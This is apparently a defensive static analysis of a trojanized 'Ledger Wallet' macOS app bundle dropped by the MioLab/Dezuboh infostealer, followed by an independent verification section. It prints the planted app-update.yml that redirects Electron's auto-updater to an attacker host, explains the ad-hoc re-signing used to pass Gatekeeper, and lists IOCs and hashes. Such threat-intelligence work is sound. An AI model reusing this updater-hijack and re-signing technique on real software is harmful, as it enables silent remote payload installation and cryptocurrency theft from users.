# Trojanized "Ledger Live" bundle analysis — stage2/ledger-wallet.zip

**Sample:** MioLab / "Nova" macOS infostealer MaaS, family "Dezuboh".
**Artifact:** `stage2/ledger-wallet.zip` — the malicious replacement the stealer ditto-extracts
into `/Applications` after `killall`-ing the real "Ledger Live" / "Ledger Wallet".
**Method:** static only. Parsed via python3 `zipfile` (store+deflate), extracted only needed
entries to `/tmp/lw`. No Mach-O executed; signatures parsed by hand from raw bytes.

---

## 1. Archive layout

- Total entries: **1190** (333 stored, 857 deflated).
- Two top-level dirs: **`Ledger Wallet.app`** and **`__MACOSX`** (AppleDouble `._*` forks,
  size 163 each — the bundle was zipped on macOS).
- Bundle is named **"Ledger Wallet.app"**, NOT the genuine **"Ledger Live.app"**.
  Display name / CFBundleName = "Ledger Wallet" (genuine = "Ledger Live"), but bundle id is
  kept as `com.ledger.live` to look legitimate.
- `Contents/` structure is a **standard Electron app**:
  - `MacOS/Ledger Wallet` (main launcher, 101,056 B)
  - `Frameworks/` (535 entries): `Electron Framework.framework`, `Squirrel.framework`
    (the auto-updater engine), `Mantle.framework`, `ReactiveObjC.framework`, and the 4
    standard helper apps (GPU/Plugin/Renderer/(main) Helper, 466,496 B each).
  - `Resources/` (59 entries): `app.asar` (86.8 MB), `icon.icns`, `app-update.yml`, `*.lproj`.
  - `Info.plist`, `PkgInfo` (`APPL????`), `_CodeSignature/CodeResources`.
- **No foreign files**: no extra/unexpected Mach-O dylibs, no `.sh`/`.command`/`.scpt`,
  no `.plist` LaunchAgent, no postinstall scripts anywhere in the bundle or inside the asar.
  The asar contains only standard Ledger Live webpack output (`.webpack/*`, `package.json`).

## 2. Main executable — genuine stub, but ad-hoc re-signed

- `Contents/MacOS/Ledger Wallet`: universal Mach-O (x86_64 + arm64), sha256
  `d067af16f5c101025913410c48b5327b37e8aa236903f6b52122c164930a3cc5`.
- It is the **genuine, unmodified Electron launcher stub** (entry → `IsRunAsNodeEnabled` →
  `ElectronMain`, links `@rpath/Electron Framework.framework`, identifier `com.ledger.live`).
  Disassembly of `__text` shows the textbook Electron bootstrap; not patched.
- **Code signature = AD-HOC (the key tell).** Both slices:
  - CodeDirectory `flags=0x2` (kSecCodeSignatureAdhoc), identifier `com.ledger.live`.
  - CMS (BlobWrapper type 0x10000) length = **8 bytes = empty** → no Developer ID / no Apple
    cert chain. The genuine Ledger Live ships signed by **Ledger SAS (Team ID CX5YS78B4F),
    Developer ID + notarized**. An ad-hoc signature on a normally Developer-ID-signed app is a
    definitive trojanization indicator.
  - The helper binary `Ledger Wallet Helper` is likewise ad-hoc (`flags=0x2`, CMS len 8,
    ident `com.ledger.live.helper`) → the **whole bundle was wholesale re-signed ad-hoc**
    after the original signature was stripped (and quarantine would be stripped at extract
    time by the stealer's `ditto`/`xattr` step).

## 3. Injected malicious component — the auto-updater redirect

The malice is NOT injected JavaScript and NOT a foreign binary. The asar JS
(`main.bundle.js` 2.39 MB, `renderer.bundle.js` 29.36 MB, the preloaders and the
`publicKeyTweakAdd.worker.js`) are **genuine, unmodified Ledger Live code**:

- No IOCs in any JS bundle. Searched `196.251.107[.]171`, `fewfwfwfwfwf[.]info`,
  `miov2iaia…`, `miolab`, `dezuboh`, `macos-stealer`, `/api/reports`, `:3000`, `.agnt`,
  `com.hlpr`. Only benign hits: `:3000` and `.online` in the renderer are Ethereum genesis
  configs / public-suffix-list / redux state — not C2. All HTTP(S) hosts in main.bundle.js
  are legitimate (`*.ledger.com`, `*.ldg-tech.com`, firebase/sentry/braze, etc.). No raw C2
  IP in the bundle.
- No seed/mnemonic/private-key capture or exfil shim, no injected `fetch`/`XMLHttpRequest`,
  no `eval`/`Function`/base64 payload in the JS.

**The single injected artifact is `Contents/Resources/app-update.yml`:**

```
provider: generic
url: hxxps://miov2iaiaoubqosiqoiajwowiwjso[.]online
updaterCacheDirName: ledger-live-desktop-updater
```
- size 117 B, sha256 `c383789cf9809290ae2a194ed44176e4fc36fbceb0260958e481a8562b0f16c9`.
- Genuine Ledger Live points `url:` at `https://download.live.ledger.com`. Here it is
  redirected to attacker host **`miov2iaiaoubqosiqoiajwowiwjso[.]online`** — the `mio` prefix
  ties it to the **MioLab** operator panel. **NEW IOC.**

### Why this is the kill-chain

The genuine (unmodified) `main.bundle.js` electron-updater logic does:
- `appUpdateConfigPath = process.resourcesPath/app-update.yml` (reads the redirected feed),
- `autoUpdater.autoDownload = true`, `autoUpdater.autoInstallOnAppQuit = true`, then
  `autoUpdater.checkForUpdates()` on launch.

So on first run the trojan app silently contacts `miov2iaiaoubqosiqoiajwowiwjso[.]online`,
downloads whatever "update" the operator serves, and (via `Squirrel.framework` /
`quitAndInstall`) auto-installs it — i.e. a self-updating dropper / remote second-stage that
the operator can swap at will (additional stealer payloads, a wallet-draining build, etc.).
Because Electron auto-update on macOS requires the package to be code-signed, the bundle being
ad-hoc re-signed is exactly what lets this Gatekeeper-bypassed app run the update flow on the
victim's machine.

### `_CodeSignature` integrity — re-sealed around the tamper

`Contents/_CodeSignature/CodeResources` seals the **malicious** files:
- `Resources/app-update.yml` → `c383789cf9809290ae2a194ed44176e4fc36fbceb0260958e481a8562b0f16c9`
  (exact match to the planted file) ,
- `Resources/app.asar` → `b6e9f44926dda38bdd080e6cf23001546aee34f4b5f5eaf94e54ebcd73afa44a`.

i.e. the attacker modified `app-update.yml`, then regenerated CodeResources and ad-hoc
re-signed — so the bundle is internally consistent but carries **no Apple/Ledger trust anchor**.

### Info.plist notes
- `CFBundleIdentifier = com.ledger.live`, version `2.133.0`, display name "Ledger Wallet".
- `NSAppTransportSecurity → NSAllowsArbitraryLoads = true` (permits cleartext HTTP — consistent
  with the stealer ecosystem's plain-HTTP C2 `hxxp://196.251.107[.]171:3000`).
- `LSEnvironment = {MallocNanoZone: 0}` only — **no** `DYLD_INSERT_LIBRARIES`, no `LSUIElement`,
  no login-item keys. The persistence the stealer adds (`com.hlpr.agent` LaunchAgent, `.agnt`)
  is dropped by the stealer separately, not by this bundle's plist.

## 4. Verdict

This is a **re-signed/quarantine-strippable clone** of legitimate Ledger Live 2.133.0, NOT a
JS-injected or binary-patched wallet skimmer. Trojanization mechanism:

1. Genuine Ledger Live is repackaged and **ad-hoc re-signed** (Developer ID stripped) so it
   runs after the stealer extracts it past Gatekeeper.
2. The **only planted file** is `app-update.yml`, redirecting the built-in Electron auto-update
   feed to MioLab host `hxxps://miov2iaiaoubqosiqoiajwowiwjso[.]online`.
3. On launch the genuine updater auto-downloads + auto-installs the operator's "update"
   (remote, swappable second-stage / wallet-drainer) over the MioLab channel.

No seed-phrase capture exists *in this bundle*; the seed/secret theft is delegated to whatever
the operator pushes through the hijacked update channel (plus the stealer's own osascript
password-phish and filegrabber documented elsewhere).

## IOCs (new from this artifact)
- Malicious updater host: **`miov2iaiaoubqosiqoiajwowiwjso[.]online`** (MioLab).
- `app-update.yml` sha256: `c383789cf9809290ae2a194ed44176e4fc36fbceb0260958e481a8562b0f16c9`.
- Trojan main exe sha256: `d067af16f5c101025913410c48b5327b37e8aa236903f6b52122c164930a3cc5`
  (ad-hoc signed, ident `com.ledger.live`).
- Bundle masquerade: app named "Ledger Wallet.app" / display "Ledger Wallet", bundle id
  `com.ledger.live`, ad-hoc signature, no notarization.

---

## ADVERSARIAL VERIFICATION (independent re-derivation, 2026-06-16)

VERDICT: **CONFIRMED** (mechanism validated; one wording nit corrected).

Re-opened files from scratch (zipfile module, manual Mach-O/codesign + asar parsing). Personally verified:

1. **Planted file = `Contents/Resources/app-update.yml`** (117 bytes), sha256
   `c383789cf9809290ae2a194ed44176e4fc36fbceb0260958e481a8562b0f16c9`.
   Content redirects electron-updater generic feed to
   `hxxps://miov2iaiaoubqosiqoiajwowiwjso[.]online`. CONFIRMED verbatim.

2. **Sealed in the (re-)signature.** CodeResources `files` dict entry
   `Resources/app-update.yml` = SHA-1 `+WVLPD0cPA+zgw56hXUzblNC4d8=`; I computed
   SHA-1 of the actual file bytes and it MATCHES. (Nit: CodeResources v1 `files`
   seal is SHA-1, not the SHA-256 the prior note implied — but the conclusion
   "attacker modified then re-sealed it" stands.)

3. **Ad-hoc re-signing CONFIRMED on BOTH slices** (manual SuperBlob parse of
   universal main exe sha256 `d067af16...`): x86_64 + arm64 each have
   CodeDirectory flags=0x2 (adhoc bit set), ident `com.ledger.live`, CMS/
   BlobWrapper slot = 8 bytes (empty, no real CMS). No notarization ticket in zip.

4. **Auto-update trigger is genuine Ledger code, fires on launch.** In
   main.bundle.js, function `Ssr` wires updater IPC events then sets
   `xu.autoUpdater.autoInstallOnAppQuit=!0; xu.autoUpdater.autoDownload=!0;
   xu.autoUpdater.checkForUpdates()`. electron-updater reads the provider URL
   from app-update.yml, so the app silently pulls + installs whatever the
   operator serves. CONFIRMED.

5. **Negatives CONFIRMED.** Zero C2/MioLab IOCs in any JS
   (main 2.4MB, renderer 29MB streamed, preloaders): no `196.251.107[.]171`,
   `fewfwfwfwfwf[.]info`, `/api/reports`, `user_id=134`, `Dezuboh`, `miolab`,
   `miov2iaiaoubqosiqoiajwowiwjso`, no `navigator.clipboard.readText` seed grab.
   `.online` hits in renderer = legit public-suffix list (eero.online etc.).
   - **app.asar is byte-for-byte genuine**: full SHA-1 of the 86MB asar =
     `etVcj3Vtjoa3HRBrPiQQ7kxHOrg=` == its CodeResources seal. No JS injection.
   - Only 4 dylibs (stock Electron libEGL/libGLESv2/libvk_swiftshader/libffmpeg);
     no foreign dylib. No LaunchAgent plist; no .sh/.scpt/.command/.py.
   - Info.plist: `NSAllowsArbitraryLoads=true`; NO `DYLD_INSERT_LIBRARIES`,
     NO `LSUIElement`; `LSEnvironment` = only benign `MallocNanoZone=0`.
   - Version 2.133.0 (package.json + Info.plist CFBundleShortVersionString).

CONCLUSION: This bundle itself contains NO seed-phrase-theft code. It is a
genuine, unmodified Ledger Live 2.133.0 whose ONLY two malicious changes are
(a) ad-hoc re-signature (Gatekeeper/notarization bypass) and (b) the hijacked
auto-update feed URL. Actual wallet-drain / seed theft is delegated to the
second-stage payload the operator pushes via `miov2iaiaoubqosiqoiajwowiwjso[.]online`.
This is NOT a false positive: the seal-matched planted yml + adhoc sig on both
slices + genuine auto-install-on-launch code is conclusive.

IOCs (verified): updater C2 `miov2iaiaoubqosiqoiajwowiwjso[.]online`;
adhoc main exe sha256 `d067af16f5c101025913410c48b5327b37e8aa236903f6b52122c164930a3cc5`;
app-update.yml sha256 `c383789cf9809290ae2a194ed44176e4fc36fbceb0260958e481a8562b0f16c9`.
